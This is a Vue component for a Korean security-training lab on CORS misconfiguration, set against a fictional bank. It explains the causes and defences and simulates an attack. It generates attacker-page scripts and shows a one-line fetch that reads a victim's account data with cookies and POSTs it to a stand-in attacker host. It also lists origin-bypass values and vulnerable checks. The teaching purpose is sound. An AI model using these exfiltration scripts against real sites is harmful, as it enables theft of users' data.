<script setup>
import { computed, onMounted, ref } from 'vue'
import '../sqli/sqli.css'
import '../lab-common.css'
import './cors.css'

const API = '/api/lessons/cors'
const TARGET_URL = 'https://api.vuln-bank.local/api/account/me'
const LEGIT_ORIGIN = 'https://www.vuln-bank.local'

const activeSection = ref('intro')
const sections = [
  { id: 'intro', number: '01', label: '취약점 소개' },
  { id: 'cause', number: '02', label: '발생 원인' },
  { id: 'practice', number: '03', label: '실습' },
]

// ── 공격 페이지 설정: 실행 위치(→ 브라우저가 붙이는 Origin)와 fetch 의 credentials 옵션 ──
const LOCATIONS = [
  { id: 'legit', label: '정상 사이트', desc: `Vuln Bank 자신의 웹 사이트(${LEGIT_ORIGIN})에서 실행합니다. 서버가 원래 허용하려던 출처라, 비교 기준으로 먼저 보내 보세요.` },
  { id: 'attacker', label: '공격자 사이트', desc: '공격자가 직접 등록한 도메인의 페이지에서 실행합니다. Origin 헤더는 브라우저가 페이지 주소로 자동으로 붙이며, 자바스크립트로 바꿀 수 없습니다.' },
  { id: 'null', label: 'sandbox iframe', desc: '공격자 페이지 안의 sandbox iframe 에서 실행합니다. sandbox 로 격리된 문서는 고유한 출처가 없어 브라우저가 Origin: null 을 보냅니다.' },
]
const CREDENTIALS = [
  { id: 'include', label: "credentials: 'include'", desc: '다른 사이트로 보내는 요청에도 피해자 브라우저에 저장된 쿠키(로그인 세션)를 함께 보냅니다.' },
  { id: 'omit', label: "credentials: 'omit'", desc: '쿠키를 보내지 않습니다. 서버는 누가 보낸 요청인지 알 수 없어 로그인되지 않은 사용자로 처리합니다.' },
]
const DOMAIN_EXAMPLES = [
  { value: 'https://evil-attacker.example', desc: '평범한 공격자 도메인입니다. 서버가 처음 보는 출처를 어떻게 처리하는지 확인할 때 씁니다.' },
  { value: 'https://attacker.example:8443', desc: '포트가 다르면 다른 출처입니다. Origin 은 scheme·host·port 세 가지로 정해집니다.' },
  { value: 'https://vuln-bank-attacker.example', desc: '서비스 이름과 비슷하지만 vuln-bank.local 과는 다른 도메인입니다. 서버의 검사 규칙이 어디까지 보는지 비교해 보세요.' },
]

const location = ref('legit')
const credentials = ref('include')
const attackerOrigin = ref('https://evil-attacker.example')

const pieces = computed(() => [
  LOCATIONS.find((l) => l.id === location.value),
  CREDENTIALS.find((c) => c.id === credentials.value),
])
const needsAttackerOrigin = computed(() => location.value !== 'legit')
const pageOrigin = computed(() => (location.value === 'legit' ? LEGIT_ORIGIN : (attackerOrigin.value.trim().replace(/\/+$/, '') || 'https://attacker.example')))
const browserOrigin = computed(() => (location.value === 'null' ? 'null' : pageOrigin.value))

const attackCode = computed(() => {
  const fetchLine = `fetch('${TARGET_URL}', { credentials: '${credentials.value}' })`
  if (location.value === 'legit') {
    return [
      `<!-- ${LEGIT_ORIGIN}/mypage (Vuln Bank 마이페이지) -->`,
      '<script>',
      `  ${fetchLine}`,
      '    .then((res) => res.json())',
      '    .then((me) => renderProfile(me))',
      '<\/script>',
    ].join('\n')
  }
  const script = [
    `${fetchLine}`,
    '  .then((res) => res.text())',
    `  .then((data) => fetch('${pageOrigin.value}/collect', { method: 'POST', body: data }))`,
  ]
  if (location.value === 'null') {
    return [
      `<!-- ${pageOrigin.value}/index.html (공격자 페이지) -->`,
      '<iframe sandbox="allow-scripts" srcdoc="<script>',
      ...script.map((line) => `  ${line}`),
      '<\/script>"></iframe>',
    ].join('\n')
  }
  return [`<!-- ${pageOrigin.value}/index.html (공격자 페이지) -->`, '<script>', ...script.map((line) => `  ${line}`), '<\/script>'].join('\n')
})

function pickDomain(value) {
  attackerOrigin.value = value
  if (location.value === 'legit') location.value = 'attacker'
}

// ── 요청 / 결과 ──────────────────────────────────────────────────────────
const loading = ref(false)
const error = ref('')
const result = ref(null)
const secureResult = ref(null)
const view = ref('vulnerable')
const progress = ref(null)

async function readJson(response) {
  try { return await response.json() } catch { return null }
}

async function post(path, payload, trackProgress = true) {
  const response = await fetch(path, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload),
  })
  const body = await readJson(response)
  if (!body) throw new Error('서버 응답을 해석하지 못했습니다.')
  if (trackProgress && body.progress) progress.value = body.progress
  if (!body.ok) throw new Error(body.error?.message || '요청을 처리하지 못했습니다.')
  return body
}

async function runLab() {
  loading.value = true
  error.value = ''
  try {
    // 같은 설정을 취약한 서버와 안전한 서버에 보내, 결과 화면에서 골라 볼 수 있게 한다.
    // 진행 상태는 취약한 서버 응답 기준이며, 실습 식별 쿠키가 먼저 정해지도록 순서대로 보낸다.
    const payload = { origin_type: location.value, attacker_origin: attackerOrigin.value, credentials: credentials.value }
    const vulnerable = await post(`${API}/attack`, payload)
    const secure = await post(`${API}/secure/attack`, payload, false)
    result.value = vulnerable
    secureResult.value = secure
  } catch (err) {
    error.value = err.message
  } finally {
    loading.value = false
  }
}

const shown = computed(() => (view.value === 'secure' && secureResult.value ? secureResult.value : result.value))

function requestText(req) {
  return [`${req.method} ${req.path} ${req.version}`, ...req.headers.map((h) => `${h.name}: ${h.value}`)].join('\n')
}
const NL = String.fromCharCode(10)
const CORS_HEADER = /^access-control-|^vary$/i
const responseLines = computed(() => {
  const res = shown.value?.data.response
  if (!res) return []
  return [
    { text: `${res.version} ${res.status} ${res.reason}`, cors: false },
    ...res.headers.map((h) => ({ text: `${h.name}: ${h.value}`, cors: CORS_HEADER.test(h.name) })),
  ]
})
const hasCorsHeader = computed(() => responseLines.value.some((line) => line.cors))

async function loadProgress() {
  try {
    const body = await readJson(await fetch(`${API}/progress`))
    if (body?.ok) progress.value = body.data.progress
  } catch {
    // 진행 상태는 첫 요청 때 다시 받아온다.
  }
}

onMounted(loadProgress)
</script>

<template>
  <div class="content lab-content lab-page cors-page">
    <div class="lab-heading"><div><div class="eyebrow"><span class="eyebrow-dot"></span> HANDS-ON LAB <span class="slash">/</span> CORS MISCONFIGURATION</div><h1>CORS 오설정</h1><p>서버의 출처(Origin) 검사가 허술할 때, 다른 사이트의 스크립트가 로그인한 사용자의 데이터를 읽어 가는 과정을 확인합니다.</p></div></div>
    <nav class="lesson-tabs" aria-label="취약점 학습 섹션">
      <button v-for="item in sections" :key="item.id" class="lesson-tab" :class="{ selected: activeSection === item.id }" @click="activeSection = item.id">
        <span>{{ item.number }}</span>{{ item.label }}
      </button>
    </nav>

    <!-- ── 01 취약점 소개 ─────────────────────────────────────────────── -->
    <section v-if="activeSection === 'intro'" class="reading-section">
      <article class="panel reading-hero">
        <div class="reading-kicker">01 · OVERVIEW</div>
        <h2>CORS 오설정이란?</h2>
        <p>CORS(Cross-Origin Resource Sharing) 오설정은 서버가 신뢰할 수 없는 출처(Origin)의 웹 페이지에도 응답을 읽도록 허용해, 공격자 사이트의 스크립트가 로그인한 사용자의 데이터를 가져갈 수 있게 되는 취약점입니다.</p>
        <p>
          브라우저에는 <b>동일 출처 정책(Same-Origin Policy, SOP)</b>이 있습니다. 출처는 <code>scheme://host:port</code> 세 가지로 정해지며,
          한 출처의 스크립트는 다른 출처로 요청을 <b>보낼 수는 있어도 그 응답을 읽을 수는 없습니다</b>.
          그래서 사용자가 은행에 로그인한 채 다른 사이트를 열어도, 그 사이트의 스크립트가 은행 API의 응답을 들여다볼 수 없습니다.
        </p>
        <p>
          CORS는 이 제한을 <b>서버가 직접 풀어 주는 장치</b>입니다. 브라우저는 다른 출처로 보내는 요청에 <code>Origin</code> 헤더를 자동으로 붙이고,
          서버가 응답에 <code>Access-Control-Allow-Origin: 그 출처</code>를 담아 보내면 그때만 스크립트가 응답을 읽게 해 줍니다.
          쿠키 같은 자격 증명이 담긴 요청이라면 <code>Access-Control-Allow-Credentials: true</code>도 있어야 합니다.
          단순한 GET·POST가 아닌 요청은 본 요청 전에 <code>OPTIONS</code> 사전 요청(preflight)으로 허용 여부를 먼저 묻습니다.
        </p>
        <p>
          문제는 서버가 이 허용 여부를 <b>잘못 판단할 때</b>입니다. 요청의 Origin을 검사 없이 그대로 돌려주거나(반사),
          <code>vuln-bank.local</code>이라는 글자가 들어 있는지만 보거나, <code>null</code> 출처를 허용하면서 자격 증명까지 허용하면,
          공격자는 피해자가 자신의 페이지를 열기만 해도 피해자의 쿠키로 API를 호출하고 그 응답을 읽어 갈 수 있습니다.
          서버는 CORS 헤더로 "이 출처는 믿어도 된다"고 브라우저에게 보증해 준 셈이 되어, 브라우저의 보호가 무력해집니다.
        </p>
        <p>
          OWASP Top 10에서는 보안 설정 오류(Security Misconfiguration, 2021 A05 · 2025 A02)에 속하며,
          CWE-942(신뢰할 수 없는 도메인을 허용하는 교차 도메인 정책), CWE-346(출처 검증 오류)으로 분류됩니다.
          설정 한 줄의 실수지만, API 전체의 데이터가 로그인한 모든 사용자를 대상으로 노출된다는 점에서 영향이 큽니다.
        </p>
      </article>

      <div class="reading-cards">
        <article class="panel reading-card">
          <span class="reading-card-icon">⚠</span>
          <h3>왜 위험한가요?</h3>
          <p>
            <b>로그인 사용자 데이터 탈취:</b> 피해자가 링크를 열기만 하면, 공격자 페이지가 피해자의 쿠키로 API를 호출해 이름·연락처·계좌·주문 내역을 읽어 갑니다.<br />
            <b>계정 탈취로 확장:</b> 응답에 담긴 API 토큰, CSRF 토큰, 비밀번호 재설정 링크를 읽으면 피해자 권한으로 송금·정보 변경 요청까지 보낼 수 있습니다.<br />
            <b>내부망 정보 노출:</b> 사내 시스템이 <code>*</code> 로 모든 출처를 허용하면, 내부망에 있는 직원의 브라우저를 거쳐 외부에서 내부 데이터를 읽을 수 있습니다.<br />
            <b>다른 취약점의 증폭:</b> 모든 하위 도메인을 신뢰하는 정책에서는 하위 도메인 하나의 XSS나 도메인 탈취가 메인 API의 데이터 유출로 이어집니다.<br />
            <b>탐지가 어려움:</b> 요청은 피해자의 정상 브라우저와 정상 쿠키로 보내지므로, 서버 로그에서는 평범한 사용자 요청과 구분하기 어렵습니다.
          </p>
        </article>
        <article class="panel reading-card">
          <span class="reading-card-icon">⌕</span>
          <h3>실제 사례</h3>
          <p>
            <b>비트코인 거래소 연구 (2016):</b> PortSwigger의 James Kettle은 "Exploiting CORS misconfigurations for Bitcoins and bounties" 발표에서, 요청의 Origin을 그대로 반사하거나 null 출처를 신뢰하는 거래소들을 찾아 사용자의 API 키를 읽어 갈 수 있음을 보였습니다.<br />
            <b>Apache Tomcat CorsFilter (2018, CVE-2018-8014):</b> CORS 필터의 기본 설정이 모든 출처와 자격 증명을 함께 허용해, 기본값 그대로 쓴 애플리케이션이 위험에 노출되었고 이후 버전에서 기본값이 바뀌었습니다.<br />
            <b>대규모 실태 조사 (USENIX Security 2018):</b> "We Still Don't Have Secure Cross-Domain Requests" 연구는 인기 웹 사이트들을 조사해 Origin 반사, 접두사·접미사 비교, null 신뢰 같은 오설정이 널리 퍼져 있음을 보고했습니다.<br />
            <b>버그 바운티:</b> Origin을 반사하면서 자격 증명을 허용한 API에서 개인정보와 토큰이 노출되는 사례는 지금도 HackerOne·Bugcrowd 등에 꾸준히 보고되는 대표 유형입니다.
          </p>
        </article>
      </div>
    </section>

    <!-- ── 02 발생 원인 ──────────────────────────────────────────────── -->
    <section v-else-if="activeSection === 'cause'" class="reading-section">
      <article class="panel reading-hero">
        <div class="reading-kicker">02 · ROOT CAUSE</div>
        <h2>요청한 출처를 믿어도 되는지 서버가 제대로 확인하지 않는 것이 원인입니다.</h2>
        <p>CORS 헤더는 브라우저에게 "이 출처의 스크립트는 응답을 읽어도 된다"고 알려 주는 허가증입니다. 서버가 허가할 출처를 정확히 가려내지 못하면, 공격자의 출처에도 허가증을 내주게 됩니다.</p>
        <p>
          <code>Origin</code> 헤더 자체는 브라우저가 붙이므로 웹 페이지의 스크립트가 위조할 수 없습니다. 하지만 <b>공격자는 Origin이 될 도메인을 직접 고를 수 있습니다</b>.
          서버가 <code>vuln-bank.local</code>이라는 글자가 들어 있는지만 본다면 공격자는 <code>vuln-bank.local.attacker.example</code>을 등록하면 되고,
          <code>null</code>을 허용한다면 sandbox iframe 하나로 Origin을 <code>null</code>로 만들 수 있습니다.
        </p>
        <p>
          여기에 <code>Access-Control-Allow-Credentials: true</code>와 <code>SameSite=None</code> 세션 쿠키가 겹치면,
          공격자 페이지에서 보낸 요청에도 피해자의 로그인 세션이 실리고 그 응답까지 읽히게 됩니다.
          개발 중에 "CORS 오류만 없애자"며 넓게 열어 둔 설정이 그대로 배포되는 경우가 가장 흔한 원인입니다.
        </p>
      </article>

      <article class="panel cause-panel">
        <div class="cors-block-title"><span>CAUSE</span><h3>주요 발생 원인</h3></div>
        <div class="cause-row"><span class="cause-number">A</span><div><h3>Origin 그대로 반사</h3><p>허용 목록을 관리하기 번거로워 요청의 Origin 값을 검사 없이 Access-Control-Allow-Origin에 그대로 넣습니다. 사실상 모든 출처를 허용하는 것과 같습니다.</p><code>resp.headers["Access-Control-Allow-Origin"] = request.headers["Origin"]</code></div></div>
        <div class="cause-row"><span class="cause-number">B</span><div><h3>허술한 출처 비교</h3><p>정확히 같은지가 아니라 포함·접두사·접미사로 비교하거나, 앵커와 점 이스케이프가 없는 정규식을 쓰면 공격자가 등록한 도메인도 통과합니다.</p><code>"vuln-bank.local" in origin  ·  origin.endswith("vuln-bank.local")  ·  /vuln-bank.local/</code></div></div>
        <div class="cause-row"><span class="cause-number">C</span><div><h3>null 출처 신뢰</h3><p>로컬 파일(file://)이나 개발 도구에서의 테스트를 위해 <code>null</code>을 허용 목록에 넣습니다. 그러나 sandbox iframe, data: URL, 일부 리다이렉트에서도 Origin은 null이 되므로 누구나 만들 수 있는 값입니다.</p><code>Origin: null  →  Access-Control-Allow-Origin: null</code></div></div>
        <div class="cause-row"><span class="cause-number">D</span><div><h3>자격 증명 허용과 넓은 정책의 결합</h3><p>브라우저는 자격 증명 요청에 와일드카드(*)를 허용하지 않습니다. 그래서 개발자가 *를 쓸 수 없자 Origin 반사로 바꾸고 Allow-Credentials: true를 붙이는데, 이것이 가장 위험한 조합입니다. 세션 쿠키가 SameSite=None이면 다른 사이트의 요청에도 쿠키가 실립니다.</p><code>Access-Control-Allow-Origin: (요청 출처)  +  Access-Control-Allow-Credentials: true</code></div></div>
        <div class="cause-row"><span class="cause-number">E</span><div><h3>하위 도메인·HTTP 출처의 일괄 신뢰와 Vary 누락</h3><p>모든 하위 도메인이나 http:// 출처까지 신뢰하면 하위 도메인의 XSS, 도메인 탈취, 중간자 공격이 곧 CORS 우회가 됩니다. 출처마다 응답이 다른데 Vary: Origin이 없으면 캐시가 다른 사용자에게 잘못된 CORS 헤더를 돌려줄 수 있습니다.</p></div></div>
      </article>

      <article class="panel flow-panel">
        <div class="cors-block-title"><span>ATTACK</span><h3>공격 과정 (자격 증명 포함 CORS 탈취)</h3></div>
        <div class="flow-step"><span>1</span><div><b>CORS 정책 탐색</b><p>민감한 정보를 돌려주는 API를 찾고, Origin 헤더를 바꿔 가며 요청해 응답에 Access-Control-Allow-Origin과 Allow-Credentials가 어떻게 붙는지 확인합니다.</p><code>curl -i https://api.vuln-bank.local/api/account/me -H "Origin: https://evil-attacker.example"</code></div><i>↓</i></div>
        <div class="flow-step"><span>2</span><div><b>허용 규칙 추론</b><p>여러 형태의 출처를 시도해 서버가 무엇을 기준으로 허용하는지 알아냅니다. 반사되는 값이 하나라도 있으면 그 규칙을 이용할 수 있습니다.</p><code>https://vuln-bank.local.attacker.example  ·  https://attackervuln-bank.local  ·  null</code></div><i>↓</i></div>
        <div class="flow-step"><span>3</span><div><b>공격용 출처 준비</b><p>규칙을 통과하는 도메인을 직접 등록하거나, null이 허용된다면 sandbox iframe을 준비합니다. 공격자는 Origin 값을 위조하는 것이 아니라 그 값이 될 출처를 고르는 것입니다.</p><code>&lt;iframe sandbox="allow-scripts" srcdoc="&lt;script&gt;…&lt;/script&gt;"&gt;</code></div><i>↓</i></div>
        <div class="flow-step"><span>4</span><div><b>공격 페이지 작성</b><p>피해자의 쿠키가 실리도록 credentials: 'include'로 API를 호출하고, 읽은 응답을 공격자 서버로 전송하는 스크립트를 페이지에 넣습니다.</p><code>fetch(API, { credentials: 'include' }).then(r =&gt; r.text()).then(d =&gt; fetch('https://attacker/collect', { method: 'POST', body: d }))</code></div><i>↓</i></div>
        <div class="flow-step"><span>5</span><div><b>피해자 유도와 탈취</b><p>로그인한 상태의 피해자에게 이벤트·쿠폰 링크 등으로 공격 페이지를 열게 합니다. 페이지가 열리는 순간 피해자 브라우저가 요청을 보내고, 서버가 허용한 CORS 헤더 덕분에 응답이 공격자에게 넘어갑니다.</p></div></div>
      </article>
    </section>

    <!-- ── 03 실습 ──────────────────────────────────────────────────── -->
    <div v-else class="lab-grid">
      <div class="lab-main">
        <article class="panel objective-panel cors-scenario-panel">
          <div class="panel-title"><span class="panel-icon">✎</span><div><h2>시나리오</h2><p>인터넷 은행 Vuln Bank</p></div></div>
          <p class="cors-scenario-text">
            <b>Vuln Bank</b>는 웹 사이트(<code>www.vuln-bank.local</code>)와 API 서버(<code>api.vuln-bank.local</code>)를 나눠 운영합니다.
            웹 사이트가 API의 응답을 읽을 수 있도록 CORS를 설정했는데, 개발자는 새 하위 사이트가 생길 때마다 설정을 고치기 싫어 "<code>vuln-bank.local</code>이 들어간 출처는 모두 허용"하도록 만들었고,
            로컬 테스트용으로 <code>null</code> 출처도 열어 두었습니다. 세션 쿠키는 <code>SameSite=None</code>입니다.
            당신은 이 은행의 보안 점검 담당자로, 로그인한 고객이 공격자 페이지를 열었을 때 고객의 계좌 정보가 새어 나갈 수 있는지 확인해야 합니다.
          </p>
        </article>
        <article class="panel objective-panel"><div class="panel-title"><span class="panel-icon target-icon">◎</span><div><h2>실습 목표</h2><p>공격자가 소유한 출처의 페이지에서 로그인한 피해자의 계정 정보를 읽어 내세요.</p></div></div><div class="objective-steps"><div><span>01</span><p>정상 사이트에서 요청을 보내 응답의 CORS 헤더를 확인합니다.</p></div><div><span>02</span><p>공격자 사이트에서 같은 요청을 보내 브라우저가 무엇을 막는지 확인합니다.</p></div><div><span>03</span><p>서버의 허용 규칙을 통과하는 출처로 피해자의 계정 정보를 읽어 냅니다.</p></div></div></article>

        <article class="panel exercise-panel">
          <div class="exercise-title"><div><div class="eyebrow muted">PRACTICE</div><h2>공격 페이지 만들기</h2></div><span class="method-pill">GET</span></div>
          <p class="exercise-description">공격 페이지가 실행될 위치와 fetch 옵션을 고르고 실행해 보세요. 피해자는 Vuln Bank에 로그인한 상태로 이 페이지를 엽니다.</p>

          <details class="cors-builder">
            <summary class="cors-builder-head"><b>입력 도우미</b><small>선택지 설명과 공격자 도메인 예시 보기 · 예시를 고르면 주소에 반영됩니다.</small><span class="cors-builder-toggle" aria-hidden="true"></span></summary>
            <div class="cors-builder-row"><span>도메인 예시</span><div class="cors-chips">
              <button v-for="item in DOMAIN_EXAMPLES" :key="item.value" type="button" class="cors-chip" :class="{ selected: needsAttackerOrigin && attackerOrigin === item.value }" @click="pickDomain(item.value)">{{ item.value }}</button>
            </div></div>
            <ul class="cors-pieces">
              <li v-for="piece in pieces" :key="piece.id">{{ piece.desc }}</li>
              <li v-for="item in DOMAIN_EXAMPLES.filter((d) => needsAttackerOrigin && d.value === attackerOrigin)" :key="item.value">{{ item.desc }}</li>
            </ul>
          </details>

          <form @submit.prevent="runLab">
            <div class="cors-field">
              <span class="cors-field-label">① 실행 위치</span>
              <div class="cors-chips" role="radiogroup" aria-label="공격 페이지 실행 위치">
                <button v-for="item in LOCATIONS" :key="item.id" type="button" role="radio" :aria-checked="location === item.id" class="cors-chip" :class="{ selected: location === item.id }" @click="location = item.id">{{ item.label }}</button>
              </div>
            </div>
            <div class="cors-field">
              <label class="cors-field-label" for="cors-attacker-origin">② 공격자 사이트 주소</label>
              <input id="cors-attacker-origin" v-model="attackerOrigin" class="cors-input" :disabled="!needsAttackerOrigin" placeholder="https://evil-attacker.example" autocomplete="off" spellcheck="false" maxlength="100" />
            </div>
            <div class="cors-field">
              <span class="cors-field-label">③ fetch 옵션</span>
              <div class="cors-chips" role="radiogroup" aria-label="credentials 옵션">
                <button v-for="item in CREDENTIALS" :key="item.id" type="button" role="radio" :aria-checked="credentials === item.id" class="cors-chip" :class="{ selected: credentials === item.id }" @click="credentials = item.id">{{ item.label }}</button>
              </div>
            </div>

            <div class="cors-code">
              <div class="cors-code-head"><b>공격 페이지 코드</b><small>브라우저가 붙일 Origin: <code>{{ browserOrigin }}</code></small></div>
              <pre>{{ attackCode }}</pre>
            </div>

            <div class="cors-actions">
              <button class="run-button" :class="{ busy: loading }" :disabled="loading" :aria-busy="loading">
                <span class="run-label run-idle" :aria-hidden="loading">피해자 브라우저에서 실행 <span class="run-arrow">→</span></span>
                <span class="run-label run-busy" :aria-hidden="!loading">실행 중…</span>
              </button>
            </div>
          </form>
        </article>

        <div v-if="error" class="alert error-alert">{{ error }}</div>

        <article v-if="result" class="panel response-panel" :class="{ refreshing: loading }" :aria-busy="loading">
          <div class="response-heading">
            <div><div class="eyebrow muted">VICTIM BROWSER</div><h2>실행 결과</h2></div>
            <span class="response-status" :class="{ 'lab-status-error': !shown.data.browser.readable }"><i></i> {{ shown.data.browser.readable ? '응답 읽기 허용' : 'CORS 차단' }}</span>
          </div>

          <div class="cors-view-switch" role="tablist" aria-label="결과를 볼 서버 선택">
            <button type="button" role="tab" :aria-selected="view === 'vulnerable'" :class="{ selected: view === 'vulnerable' }" @click="view = 'vulnerable'">취약한 서버</button>
            <button type="button" role="tab" :aria-selected="view === 'secure'" :class="{ selected: view === 'secure' }" @click="view = 'secure'">안전한 서버</button>
          </div>

          <div class="cors-block-label">① 피해자 브라우저가 보낸 요청 <small>Origin과 Cookie는 브라우저가 자동으로 붙입니다</small></div>
          <pre class="cors-packet">{{ requestText(shown.data.request) }}</pre>

          <div class="cors-block-label">② 서버 응답 <small>서버는 출처와 관계없이 응답을 보냅니다</small></div>
          <pre class="cors-packet"><template v-for="(line, index) in responseLines" :key="index"><mark v-if="line.cors">{{ line.text }}</mark><template v-else>{{ line.text }}</template>{{ NL }}</template><span v-if="!hasCorsHeader" class="cors-missing">(CORS 헤더 없음){{ NL }}</span>{{ NL + shown.data.response.body }}</pre>

          <div class="cors-block-label">③ 브라우저의 CORS 검사</div>
          <ul class="cors-checks">
            <li v-for="check in shown.data.browser.checks" :key="check.label" :class="check.ok ? 'pass' : 'fail'">
              <span class="cors-check-mark">{{ check.ok ? '✓' : '✗' }}</span>
              <span><b>{{ check.label }}</b><small>{{ check.detail }}</small></span>
            </li>
          </ul>

          <div class="cors-block-label">④ 공격 페이지 스크립트가 받은 값</div>
          <div class="cors-script-result" :class="shown.data.browser.readable ? 'readable' : 'blocked'">
            <p v-if="shown.data.browser.console_error" class="cors-console"><b>Console</b>{{ shown.data.browser.console_error }}</p>
            <pre>{{ shown.data.browser.script_result }}</pre>
          </div>

          <div class="lab-verdict" :class="shown.evaluation.success ? 'lab-verdict-success' : 'lab-verdict-fail'">
            <template v-if="view === 'secure' && secureResult">
              <b>{{ shown.data.browser.readable ? '안전한 서버: 허용 목록의 출처만 응답 읽기 허용' : '안전한 서버: 응답 읽기 차단' }}</b>
              <p>안전한 서버는 https://www.vuln-bank.local 과 정확히 같은 출처에만 CORS 헤더를 붙입니다. 글자가 비슷한 도메인이나 null 출처에는 헤더를 주지 않으므로, 브라우저가 공격 페이지의 읽기를 막습니다.</p>
            </template>
            <template v-else>
              <b>{{ shown.evaluation.success ? '실습 성공' : '아직 성공하지 못했습니다' }}</b>
              <p>{{ shown.evaluation.reason }}</p>
            </template>
          </div>
        </article>

        <article v-if="result?.evaluation.success && view === 'vulnerable'" class="panel cors-attack-result">
          <div class="response-heading">
            <div><div class="eyebrow muted">SIMULATED ATTACK RESULT</div><h2>발생 가능한 공격 결과</h2></div>
            <span class="detected">계정 정보 유출</span>
          </div>
          <p>{{ result.evaluation.simulated_impact }}</p>
        </article>

        <article v-if="progress?.solved && progress.code" class="panel response-panel">
          <div class="response-heading"><div><div class="eyebrow muted">CODE REVIEW</div><h2>취약한 코드와 안전한 코드</h2></div></div>
          <div class="lab-code-grid">
            <div><div class="lab-code-label lab-code-bad">취약한 코드 · vulnerable.py</div><pre class="lab-code">{{ progress.code.vulnerable }}</pre></div>
            <div><div class="lab-code-label lab-code-good">안전한 코드 · secure.py</div><pre class="lab-code">{{ progress.code.secure }}</pre></div>
          </div>
          <ul class="lab-defense"><li v-for="item in progress.defense" :key="item">{{ item }}</li></ul>
        </article>
      </div>

      <aside class="lab-aside">
        <article class="panel info-panel"><div class="aside-title"><span class="aside-symbol">⌁</span><h3>취약점 정보</h3></div><div class="info-item"><small>분류</small><b>Security Misconfiguration · CORS</b></div><div class="info-item"><small>대상 API</small><b><span class="method-dot">GET</span> api.vuln-bank.local/api/account/me</b></div><div class="info-item"><small>피해자 상태</small><b>로그인됨 · 세션 쿠키 SameSite=None</b></div><div class="info-item"><small>탈취 목표</small><b>피해자의 계정 정보</b></div></article>
        <article class="panel tip-panel">
          <div class="tip-heading"><span>✦</span> 학습 힌트</div>
          <template v-if="progress">
            <p v-if="progress.solved">실습을 완료했습니다. 안전한 서버 비교와 코드 리뷰를 살펴보세요.</p>
            <ol v-if="progress.hints.length" class="lab-hints"><li v-for="hint in progress.hints" :key="hint">{{ hint }}</li></ol>
            <p v-if="!progress.solved && progress.next_hint_in">{{ progress.next_hint_in }}번 더 실패하면 다음 힌트가 공개됩니다. ({{ progress.hints.length }}/{{ progress.total_hints }})</p>
            <p v-else-if="!progress.solved && !progress.next_hint_in">모든 힌트가 공개되었습니다.</p>
            <div class="tip-divider"></div><small>실패 {{ progress.failures }}회 · 힌트는 {{ progress.failures_per_hint }}번 실패할 때마다 하나씩 공개됩니다.</small>
          </template>
          <p v-else>공격 페이지를 실행하면 진행 상황에 따라 힌트가 공개됩니다.</p>
        </article>
        <div class="safety-note"><span>ⓘ</span><p>이 실습은 실제 네트워크 요청 없이 가상 서버와 가상 피해자 데이터로 브라우저의 CORS 검사를 재현합니다.</p></div>
      </aside>
    </div>
  </div>
</template>
